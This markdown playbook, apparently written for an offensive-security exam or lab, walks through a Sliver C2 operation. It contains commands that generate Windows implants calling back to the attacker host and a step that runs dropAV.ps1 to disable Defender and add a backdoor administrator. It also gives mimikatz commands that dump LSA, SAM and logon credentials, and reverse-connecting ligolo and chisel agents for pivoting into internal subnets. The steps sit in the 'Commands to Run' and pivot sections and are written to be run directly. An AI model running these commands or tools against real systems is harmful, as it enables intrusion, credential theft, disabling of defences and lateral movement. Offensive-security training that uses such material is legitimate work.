# Sliver C2 usage (minimal C2)

> **SUPERSEDED (2026-12-25)**: the canonical exam skill version of this document
> lives at `collection/c2-sliver.md`. If this file and that skill disagree, the
> collection skill wins (precedence: `collection/README.md`). Kept as legacy
> reference.

`help` and `<command> --help` in the console always show current flags.
Work only against assigned targets.
For packing the beacon shellcode with zero-loader, see `reference/zero-loader-usage.md`.

## 1) Start

- Start the console: run `sliver` in a terminal (after a reboot, `systemctl start sliver` if it was installed as a service).
- Get the Kali target-network IP with `ip a` (usually `tun0`) - this is `<KALI_IP>` below.

## 2) Listener

```
sliver > mtls                  # mTLS listener, default tcp/8888 
sliver > jobs                  # list listeners; `jobs kill <id>` stops one
```

## 3) Beacon generation (default workflow)

```
sliver > generate beacon --mtls <KALI_IP>:8888 --os windows --arch amd64 --format exe --seconds 60 --jitter 30 --save beac.exe
```

- `--seconds` = check-in interval, `--jitter` = randomization of the interval.
- Deliver the produced EXE to the target; first check-in appears within `--seconds`.

## 4) Session generation (interactive implant)

```
sliver > generate --mtls <KALI_IP>:8888 --os windows --arch amd64 --format exe --save sess.exe
```

## 5) Beacon -> session

```
sliver > sessions                 # list interactive sessions
sliver > beacons                  # list beacons; `beacons watch` for live check-ins
sliver > use <id-or-prefix>       # interact (tab-completes; blue prompt = beacon, red = session)
sliver (BEACON) > interactive     # task the beacon to open an interactive session
sliver (BEACON) > tasks           # list tasks; `tasks fetch <id>` shows old output
sliver (SESSION) > close          # close the session, beacon keeps checking in
```

- `interactive` works only over C2 protocols compiled into the implant
  (here: mTLS from the `--mtls` flag).
- Some commands (`shell`, `portfwd`) only work over interactive sessions - run
  `interactive` first.

## 6) Commands to Run 
With initial access, attempt to privilege escalate. Search for standard privilege escalation vectors on both Linux and Windows, sticking to LolBins as much as possible to do detection. 

If that fails, search for credentials on the system, including SSH private keys, kerberos tickets, config files. Also, using sliver, use `sharp-hound-4` in that session to collect data and enumerate the local domain, download to kali. TODO: Either tell user to upload manually, or some llm powered attack vector analyzer thingy

Before attempting to run/load any powershell script, always execute
```
Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force
```

As root, immediately do the following:
- Upload `dropAV.ps1` and execute it with `.\dropAV.ps1`. This will disable Defender, enable RDP, winRM, and add user `Hector:<PASSWORD>` to the local Administrators group. 
- When execution is done, or if execution hangs after 4 minutes, in sliver, execute the following:
```sliver
mimikatz privilege::debug
mimikatz token::elevate
mimikatz lsadump::lsa /patch
mimikatz lsadump::sam
mimikatz lsadump::secrets
mimikatz sekurlsa::logonpasswords 
mimikatz sekurlsa::logonpasswords /full
```

Useful NTLM credentials, Passwords, Usernames should be saved to the appropriate credential file (specify the name!)

Run `ipconfig` on windows and `ip a` on Linux to determine if there is a second internal subnet listening. If there is, establish a ligolo pivot with the following commands. (Note that sometimes need to pivot as low privileged user, not always pivot as admin). The `agent` and `proxy` binaries can be found on kali at `/home/kali/Desktop/ligolo`. 

```
# In a persistent terminal on kali (do not kill this terminal/process)
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up 
sudo ./proxy -selfcert

# In the victim, transfer agent/agent.exe for the corresponding system over
agent.exe -connect <KALI-IP>:11601 -ignore-cert // If windows
agent -connect <KALI-IP>:11601 -ignore-cert // If Linux

# In the ligolo kali terminal
session
<select that new session>
ifconfig <Using the new Ipv4 address of the new subnet>

# On a new kali terminal
sudo ip route add <New Ipv4 address with 0 octet at the end>/24 dev ligolo

# Back to ligolo kali terminal
start
```

If a double pivot has to be established,
```
# In a kali terminal
sudo ip tuntap add user kali mode tun ligolo_double
sudo ip link set ligolo_double up

# On active liglo (<PIVOT1_IP>)
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp

# On second compromised host where agent has been transferred to
./agent -connect <PIVOT1_IP>:11601 -ignore-cert

# When successful, on own kali
sudo ip route add <SUBNET_2>/24 dev ligolo_double

# On ligolo console, session, select the new one (2) 
start --tun ligolo_double
```

Only if ligolo fails should chisel be used
```
On server:
```zsh
./chisel server -p [port] --reverse
```

On Client:
```zsh
./chisel client 1.1.1.1:8000 R:socks
```

```